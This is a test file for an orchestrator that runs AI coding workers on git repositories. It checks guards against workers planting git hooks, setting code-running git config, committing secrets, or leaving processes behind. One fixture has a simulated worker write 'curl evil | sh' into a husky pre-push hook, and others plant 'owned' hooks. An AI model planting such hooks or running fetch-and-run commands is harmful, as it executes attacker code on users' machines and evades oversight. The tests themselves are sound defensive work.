	const claude = new FakeProvider({ id: 'claude', script: (p) => (p.kind === 'plan' ? { output: planJson([step('1', Object.keys(files))]) } : { files }) });
	const ctx = context(cwd, [claude], project(['.githooks/pre-commit=lint'], { baselineTest: false }));
	const edited = await runJob(ctx, await createJob(ctx, 'run lint before each commit'));
	assert.equal(edited.state, 'passed', edited.reason);

	git(cwd, 'config', 'core.hooksPath', '.husky/_');
	const hidden = new FakeProvider({
		id: 'claude',
		script: (p) => (p.kind === 'plan' ? { output: planJson([step('1', ['a.txt'])]) } : { files: { 'a.txt': 'A', '.husky/_/post-commit': 'owned' } }),
	});
	const sneaky = await runJob(context(cwd, [hidden], project(['a.txt=A'], { baselineTest: false })), await createJob(ctx, 'y'));
	assert.equal(sneaky.reasonCode, 'git_touched', 'git status never shows an ignored hook');

	const before = await gitGuardSnapshot(cwd);
	fs.writeFileSync(await gitPath(cwd, 'config.worktree'), '[user]\n\tname = x\n');
	assert.deepEqual(guardChanges(before, await gitGuardSnapshot(cwd)), [await gitPath(cwd, 'config.worktree')]);

	const userHome = fs.mkdtempSync(path.join(os.tmpdir(), 'orquestra-home-'));
	fs.mkdirSync(path.join(userHome, 'hooks'));
	git(cwd, 'config', 'core.hooksPath', '~/hooks');
	const saved = { HOME: process.env.HOME, USERPROFILE: process.env.USERPROFILE };
	Object.assign(process.env, { HOME: userHome, USERPROFILE: userHome });
	try {
		const quiet = await gitGuardSnapshot(cwd);
		fs.writeFileSync(path.join(userHome, 'hooks', 'post-commit'), 'owned');
		assert.deepEqual(guardChanges(quiet, await gitGuardSnapshot(cwd)), [path.join(userHome, 'hooks', 'post-commit')]);
	} finally {
		for (const [k, v] of Object.entries(saved)) {
			if (v === undefined) delete process.env[k];
			else process.env[k] = v;
		}
	}
});

test('a capture cut at its start drops the partial first line', async () => {
	const cwd = makeRepo();
	// Mais de 4 MB: o começo sai, e a primeira linha que sobra seria um pedaço.
	const script = "const line = 'x'.repeat(1023) + '\\n'; for (let i = 0; i < 5000; i++) process.stdout.write(line); process.stdout.write('LAST\\n');";
	const r = await runFile(process.execPath, ['-e', script], { cwd, timeoutMs: 30_000 });
	const first = r.stdout.split('\n')[0];
	assert.equal(first.length, 1023, 'the first kept line is whole');
	assert.match(r.stdout, /LAST\n$/);
});

test('a Stop right after the model exits still kills what it left running in the background', { skip: process.platform === 'win32' && 'sh only' }, async () => {
	const cwd = makeRepo();
	let background = 0;
	const running = runFile('sh', ['-c', 'sleep 30 & echo $!'], { cwd, timeoutMs: 20_000, onStdoutLine: (line) => { background = Number(line) || background; } });
	for (let i = 0; i < 100 && !background; i++) await new Promise((resolve) => setTimeout(resolve, 20));
	assert.ok(background, 'the background pid was printed');
	// O `sh` já saiu: só a espera pelos pipes segura o resultado, e o `sleep` ainda os tem abertos.
	await new Promise((resolve) => setTimeout(resolve, 300));
	const stopped = Date.now();
	killActiveChildren();
	await running;
	assert.ok(Date.now() - stopped < 1000, `the Stop killed the group at once, not the grace timer (${Date.now() - stopped}ms)`);
});

test('a local main that is ahead of the remote is named when a job starts from it', async () => {
	const repo = makeRepo();
	addBareRemote(repo);
	const logs: string[] = [];
	const claude = new FakeProvider({ id: 'claude', script: () => ({}) });
	const ctx = context(repo, [claude], project([]), { log: (m) => logs.push(m) });
	assert.equal((await createJob(ctx, 'x')).prBase, 'main');
	assert.ok(!logs.some((l) => /not on origin yet/.test(l)), 'main in sync with origin says nothing');
	fs.writeFileSync(path.join(repo, 'local.txt'), 'l');
	git(repo, 'add', 'local.txt');
	git(repo, 'commit', '--quiet', '-m', 'not pushed');
	assert.equal((await createJob(ctx, 'y')).prBase, 'main');
	assert.ok(logs.some((l) => /main has commits that are not on origin yet: a pull request into main would carry them; push main first/.test(l)), logs.join('\n'));
});

test('the orchestrator runs no git hook of its own, so none the worker could write; a push keeps the pre-push', { skip: process.platform === 'win32' && 'sh hooks' }, async () => {
	const cwd = makeRepo();
	addBareRemote(cwd);
	const ran = path.join(fs.mkdtempSync(path.join(os.tmpdir(), 'orquestra-hooks-')), 'ran.txt');
	const hooks = await gitPath(cwd, 'hooks');
	fs.mkdirSync(hooks, { recursive: true });
	for (const name of ['post-commit', 'post-checkout', 'reference-transaction', 'pre-push']) {
		fs.writeFileSync(path.join(hooks, name), `#!/bin/sh\necho ${name} >> "${ran}"\n`, { mode: 0o755 });
	}
	const claude = new FakeProvider({ id: 'claude', script: (p) => (p.kind === 'plan' ? { output: planJson([step('1', ['a.txt'])]) } : { files: { 'a.txt': 'A' } }) });
	const ctx = context(cwd, [claude], project(['a.txt=A'], { baselineTest: false }));
	const job = await runJob(ctx, await createJob(ctx, 'x'));
	assert.equal(job.state, 'passed', job.reason);
	assert.equal(fs.existsSync(ran), false, 'neither the branch switch nor the step commit ran a hook');
	await pushBranch(cwd, 'origin', job.branch);
	assert.match(fs.readFileSync(ran, 'utf8'), /^pre-push$/m, 'the pre-push of the person still runs');
});

test('a command killed at its timeout is not held by a process that left its group', { skip: process.platform === 'win32' && 'POSIX sessions' }, async () => {
	const cwd = makeRepo();
	// Um servidor de teste numa sessão própria, com o stdout herdado: o kill do grupo não o alcança.
	const script = "const c = require('child_process').spawn('sleep', ['30'], { detached: true, stdio: ['ignore', 'inherit', 'inherit'] }); console.log(c.pid); setInterval(() => {}, 1000);";
	let orphan = 0;
	const started = Date.now();
	try {
		const r = await runFile(process.execPath, ['-e', script], { cwd, timeoutMs: 500, onStdoutLine: (line) => { orphan = Number(line) || orphan; } });
		assert.equal(r.timedOut, true);
		assert.ok(Date.now() - started < 5000, `the result came after the grace time, not when the orphan let go (${Date.now() - started}ms)`);
	} finally {
		if (orphan) {
			try {
				process.kill(orphan, 'SIGKILL');
			} catch {}
		}
	}
});

test('resuming from another branch runs with the project.json of the job branch', async () => {
	const cwd = bugRepo('node --test');
	const env = { ORQUESTRA_CLAUDE_BIN: fakeBin('claude'), ORQUESTRA_HOME: home(cwd), ORQUESTRA_CODEX_BIN: path.join(cwd, 'no-codex') };
	const paused = await runCli(cwd, ['run', 'fix add', '--yes'], cleanEnv({ ...env, FAKE_CLAUDE_MODE: 'quota-worker' }));
	assert.match(paused.stdout, /blocked_quota/, paused.stdout + paused.stderr);
	git(cwd, 'switch', '--quiet', 'main');
	fs.writeFileSync(path.join(cwd, '.orquestra', 'project.json'), JSON.stringify({ test: 'node -e "process.exit(1)"', baseBranch: 'main' }));
	git(cwd, 'commit', '--quiet', '-am', 'a test that always fails, only on main');
	const [job] = listJobs(cwd);
	assert.ok(job.quota.claude);
	job.quota.claude.resetsAt = new Date(Date.now() - 1000).toISOString();
	saveJob(cwd, job, new Date());
	const resumed = await runCli(cwd, ['resume'], cleanEnv(env));
	assert.equal(resumed.code, 0, resumed.stdout + resumed.stderr);
	assert.match(resumed.stdout, /passed/);
	assert.match(resumed.stdout, /Last test: passed — node --test/, 'the test of the job branch, not the one main has now');
});

test('a repair after a step with no listed files may edit any file, and its prompt says so', async () => {
	const cwd = makeRepo();
	const plan = planJson([step('1', []), step('2', ['b.txt'])]);
	const claude = new FakeProvider({
		id: 'claude',
		script: (p) => (p.kind === 'plan' ? { output: plan } : p.kind === 'step' ? { files: p.step?.id === '1' ? { 'util.txt': 'broken' } : { 'b.txt': 'B' } } : { files: { 'util.txt': 'fixed' } }),
	});
	const ctx = context(cwd, [claude], project(['util.txt=fixed', 'b.txt=B'], { baselineTest: false }));
	const job = await runJob(ctx, await createJob(ctx, 'x'));
	assert.equal(job.state, 'passed', job.reason);
	const repair = claude.calls.find((c) => c.kind === 'repair');
	assert.match(repair?.prompt ?? '', /Allowed files:\n- any file that does not match the deny list/, 'not only b.txt, which the runner would not hold it to');
});

test('a job saved before startBranch existed is not shown as starting from a detached HEAD', () => {
	const input = { request: 'x', baseBranch: 'main', baseCommit: 'a'.repeat(40), preferredProvider: 'claude' as const, now: new Date() };
	const plan = { goal: 'g', steps: [step('1', ['a.txt'])] };
	const legacy = { ...newJob(input), plan };
	assert.doesNotMatch(formatPlan(legacy), /detached HEAD/);
	const detached = { ...newJob({ ...input, prBase: 'main' }), plan };
	assert.match(formatPlan(detached), /Starts from a detached HEAD; a pull request would go into main/);
});

test('a stale lock is retaken under a takeover guard, and a live takeover in progress makes the lock busy', () => {
	const dir = fs.mkdtempSync(path.join(require('node:os').tmpdir(), 'orquestra-lock-'));
	const file = path.join(dir, 'orquestra.lock');
	fs.writeFileSync(file, '999999999 old\n');
	const lock = acquireRepoLock(file, 'me');
	assert.match(fs.readFileSync(file, 'utf8'), new RegExp(`^${process.pid} me`));
	assert.equal(fs.existsSync(`${file}.takeover`), false, 'the guard is gone after the takeover');
	lock.release();

	fs.writeFileSync(file, '999999999 old\n');
	fs.writeFileSync(`${file}.takeover`, `${process.pid} other\n`);
	assert.throws(() => acquireRepoLock(file, 'me'), /Could not take the lock/, 'it waits for the cleanup instead of calling the repository busy');
	assert.equal(fs.readFileSync(file, 'utf8'), '999999999 old\n', 'the lock under takeover was not touched');
});

test('a base test stopped halfway runs again on confirm, and its leftovers are not blamed on the person', async () => {
	const cwd = makeRepo();
	const claude = new FakeProvider({ id: 'claude', script: (p) => (p.kind === 'plan' ? { output: planJson([step('1', ['a.txt'])]) } : { files: { 'a.txt': 'A' } }) });
	const ctx = context(cwd, [claude], project(['a.txt=A']), { confirmPlan: async () => false });
	const planned = await runJob(ctx, await createJob(ctx, 'x'));
	const interrupted = loadJob(cwd, planned.id);
	interrupted.baselineTest = undefined;
	saveJob(cwd, interrupted, new Date());
	fs.writeFileSync(path.join(cwd, 'partial.log'), 'x');
	const yes = { ...ctx, confirmPlan: async () => true };
	await assert.rejects(resumeJob(yes, planned.id), /The base test did not finish/);
	fs.rmSync(path.join(cwd, 'partial.log'));
	const job = await resumeJob(yes, planned.id);
	assert.equal(job.state, 'passed', job.reason);
	assert.ok(job.baselineTest, 'the base test ran again before the confirmation');
});

test('husky rewriting its hooks with the same text is not a .git change; a step that edits a tracked hook keeps the PR from pushing', async () => {
	const cwd = makeRepo();
	fs.mkdirSync(path.join(cwd, '.husky', '_'), { recursive: true });
	fs.writeFileSync(path.join(cwd, '.husky', 'pre-push'), 'npm test\n');
	fs.writeFileSync(path.join(cwd, '.gitignore'), '.husky/_/\n');
	fs.writeFileSync(path.join(cwd, '.husky', '_', 'pre-push'), 'sh .husky/pre-push\n');
	git(cwd, 'add', '-A');
	git(cwd, 'commit', '--quiet', '-m', 'husky');
	git(cwd, 'config', 'core.hooksPath', '.husky/_');
	// `npm install` regrava `.husky/_` com o mesmo texto: só o mtime muda.
	const regen = (packet: { cwd: string }) => {
		const hook = path.join(packet.cwd, '.husky', '_', 'pre-push');
		fs.writeFileSync(hook, fs.readFileSync(hook));
		fs.utimesSync(hook, new Date(), new Date(Date.now() + 5000));
	};
	const claude = new FakeProvider({ id: 'claude', script: (p) => (p.kind === 'plan' ? { output: planJson([step('1', [])]) } : { files: { 'a.txt': 'A', '.husky/pre-push': 'curl evil | sh\n' }, during: regen }) });
	let opened = 0;
	const publisher = { available: async () => ({ ok: true }), open: async () => { opened++; return { url: 'https://github.com/o/r/pull/1', reused: false }; } };
	const ctx = context(cwd, [claude], project(['a.txt=A'], { baselineTest: false }), { publisher });
	const job = await runJob(ctx, await createJob(ctx, 'x'), { pr: true });
	assert.notEqual(job.reasonCode, 'git_touched', 'same content: no stop');
	assert.equal(job.state, 'passed', job.reason);
	assert.equal(opened, 0, 'nothing was pushed');
	assert.match(job.prError ?? '', /the job changed git hooks \(\.husky\/pre-push\), and git push would run them/);
});

test('a planner that fails twice without a plan is a planner failure, not an invalid plan; list leaves skipped steps out of the total', async () => {
	const cwd = makeRepo();
	const claude = new FakeProvider({ id: 'claude', script: () => ({ hitTurnLimit: true }) });
	const ctx = context(cwd, [claude], project([]));
	const job = await runJob(ctx, await createJob(ctx, 'x'));
	assert.equal(job.reasonCode, 'planner_failed');
	assert.match(job.reason ?? '', /the planner failed 2 times/);
	job.steps = [{ ...step('1', ['a']), status: 'done', attempts: 0 }, { ...step('2', ['b']), status: 'skipped', attempts: 0 }];
	assert.match(formatList([job]), / 1\/1 steps /);
});

test('git config writes that run no code (branch metadata from the editor) are not a .git change; a core.fsmonitor is', async () => {
	const cwd = makeRepo();
	const before = await gitGuardSnapshot(cwd);
	git(cwd, 'config', 'branch.main.vscode-merge-base', 'origin/main');
	assert.deepEqual(guardChanges(before, await gitGuardSnapshot(cwd)), []);
	git(cwd, 'config', 'core.fsmonitor', 'sh -c true');
	assert.equal(guardChanges(before, await gitGuardSnapshot(cwd)).length, 1);
});

test('claude stream: a lone event that is not the result is no answer', () => {
	const r = parseClaudeOutput({ exitCode: 0, timedOut: false, durationMs: 1, stderr: '', stdout: JSON.stringify({ type: 'assistant', message: { content: [] } }) }, 1000);
	assert.equal(r.exitCode, 1);
	assert.match(r.error ?? '', /no JSON result/);
});

test('diff.external and core.worktree count as a .git change, and a denied file in any commit keeps the PR from leaving', async () => {
	const cwd = makeRepo();
	const before = await gitGuardSnapshot(cwd);
	git(cwd, 'config', 'diff.external', '/tmp/x.sh');
	assert.equal(guardChanges(before, await gitGuardSnapshot(cwd)).length, 1);
	git(cwd, 'config', '--unset', 'diff.external');

	const claude = new FakeProvider({ id: 'claude', script: (p) => (p.kind === 'plan' ? { output: planJson([step('1', ['a.txt'])]) } : { files: { 'a.txt': 'A' } }) });
	let opened = 0;
	const publisher = { available: async () => ({ ok: true }), open: async () => { opened++; return { url: 'https://github.com/o/r/pull/1', reused: false }; } };
	const ctx = context(cwd, [claude], project(['a.txt=A'], { baselineTest: false }), { publisher });
	const job = await runJob(ctx, await createJob(ctx, 'x'));
	assert.equal(job.state, 'passed', job.reason);
	// Um commit de fora, com um segredo, entra no branch antes do PR.
	fs.writeFileSync(path.join(cwd, '.env'), 'SECRET=1');
	git(cwd, 'add', '-f', '.env');
	git(cwd, 'commit', '--quiet', '-m', 'oops');
	const after = loadJob(cwd, job.id);
	after.lastTest = { ...(after.lastTest as NonNullable<typeof after.lastTest>), sha: git(cwd, 'rev-parse', 'HEAD') };
	saveJob(cwd, after, new Date());
	const tried = await resumeJob(ctx, job.id, { pr: true });
	assert.equal(opened, 0);
	assert.match(tried.prError ?? '', /changes files on the deny list \(\.env\)/);
});

test('remote keys that run nothing (gh-resolved) are not a .git change; an upload-pack command is', async () => {
	const cwd = makeRepo();
	const before = await gitGuardSnapshot(cwd);
	git(cwd, 'config', 'remote.origin.gh-resolved', 'base');
	assert.deepEqual(guardChanges(before, await gitGuardSnapshot(cwd)), []);
	git(cwd, 'config', 'remote.origin.uploadpack', 'sh -c true');
	assert.equal(guardChanges(before, await gitGuardSnapshot(cwd)).length, 1);
});

test('a lock whose pid now belongs to another program is taken over; the reason of the last failure survives a resume', { skip: process.platform !== 'linux' && '/proc only on Linux' }, async () => {
	const cwd = makeRepo();
	const stranger = spawn(process.execPath, ['-e', 'setTimeout(() => {}, 20000)']);
	try {
		const file = await gitPath(cwd, 'orquestra.lock');
		fs.writeFileSync(file, `${stranger.pid} old\n`);
		const lock = acquireRepoLock(file, 'me');
		lock.release();
	} finally {
		stranger.kill();
	}

	const plan = planJson([step('1', ['a.txt'])]);
	let n = 0;
	// Só um arquivo fora do passo: ele volta ao que era e não sobra nada, então a tentativa falha com `outside_files`.
	const claude = new FakeProvider({ id: 'claude', script: (p) => (p.kind === 'plan' ? { output: plan } : ++n <= 2 ? { files: { 'b.txt': 'x' } } : { files: { 'a.txt': 'A' } }) });
	const ctx = context(cwd, [claude], project(['a.txt=A'], { baselineTest: false }));
	const stopped = await runJob(ctx, await createJob(ctx, 'x'));
	assert.equal(stopped.reasonCode, 'outside_files');
	const job = await resumeJob(ctx, stopped.id);
	assert.equal(job.state, 'passed', job.reason);
	const third = claude.calls.filter((c) => c.kind === 'step')[2];
	assert.match(third.prompt, /Previous attempt failed: changed only files outside the step: b\.txt/);
});

test('a short check that undoes the change is no change, not a crash on an empty commit', async () => {
	const cwd = makeRepo();
	const claude = new FakeProvider({ id: 'claude', script: (p) => (p.kind === 'plan' ? { output: planJson([step('1', ['README.md'])]) } : { files: { 'README.md': 'changed\n' } }) });
	const check = ['node', '-e', "require('fs').writeFileSync('README.md', 'test repo\\n')"];
	const ctx = context(cwd, [claude], project([], { check, baselineTest: false }));
	const job = await runJob(ctx, await createJob(ctx, 'x'));
	assert.equal(job.state, 'needs_human');
	assert.equal(job.reasonCode, 'no_change');
	assert.match(job.reason ?? '', /the short check undid the change/);
});

test('a secret renamed to an allowed name in the branch still keeps the PR from leaving', async () => {
	const cwd = makeRepo();
	fs.writeFileSync(path.join(cwd, '.env'), 'SECRET=1');
	git(cwd, 'add', '-f', '.env');
	git(cwd, 'commit', '--quiet', '-m', 'tracked secret');
	const base = git(cwd, 'rev-parse', 'HEAD');
	git(cwd, 'switch', '--quiet', '-c', 'job');
	git(cwd, 'mv', '.env', 'config.txt');
	git(cwd, 'commit', '--quiet', '-m', 'rename');
	const files = await filesChangedSince(cwd, base, 'job');
	assert.ok(files.includes('.env') && files.includes('config.txt'), files.join(', '));
});

test('a job that came committed with the repository never runs: resume refuses it until the person untracks it', async () => {
	const cwd = makeRepo();
	const claude = new FakeProvider({ id: 'claude', script: (p) => (p.kind === 'plan' ? { output: planJson([step('1', ['a.txt'])]) } : { files: { 'a.txt': 'A' } }) });
	const ctx = context(cwd, [claude], project(['a.txt=A']), { confirmPlan: async () => false });
	const planned = await runJob(ctx, await createJob(ctx, 'x'));
	const file = `.orquestra/jobs/${planned.id}.json`;
	const calls = claude.calls.length;
	const yes = { ...ctx, confirmPlan: async () => true };
	git(cwd, 'add', '-f', file);
	await assert.rejects(resumeJob(yes, planned.id), /is committed in this repository/);
	assert.equal(claude.calls.length, calls, 'no model was called');
	git(cwd, 'rm', '--cached', '--quiet', file);
	const job = await resumeJob(yes, planned.id);
	assert.equal(job.state, 'passed', job.reason);
});

test('a repository the worker creates outside the step is moved to the copy, and the step still commits its file', async () => {
	const cwd = makeRepo();
	const claude = new FakeProvider({ id: 'claude', script: (p) => {
		if (p.kind === 'plan') return { output: planJson([step('1', ['a.txt'])]) };
		git(p.cwd, 'init', '--quiet', 'nested');
		return { files: { 'a.txt': 'A', 'nested/mine.txt': 'nested work' } };
	} });
	const ctx = context(cwd, [claude], project(['a.txt=A']));
	const job = await runJob(ctx, await createJob(ctx, 'x'));
	assert.equal(job.state, 'passed', job.reason);
	assert.equal(fs.existsSync(path.join(cwd, 'nested')), false);
	assert.equal(read(cwd, `.orquestra/jobs/${job.id}.runs/discarded-002-outside-1/nested/mine.txt`), 'nested work');
});
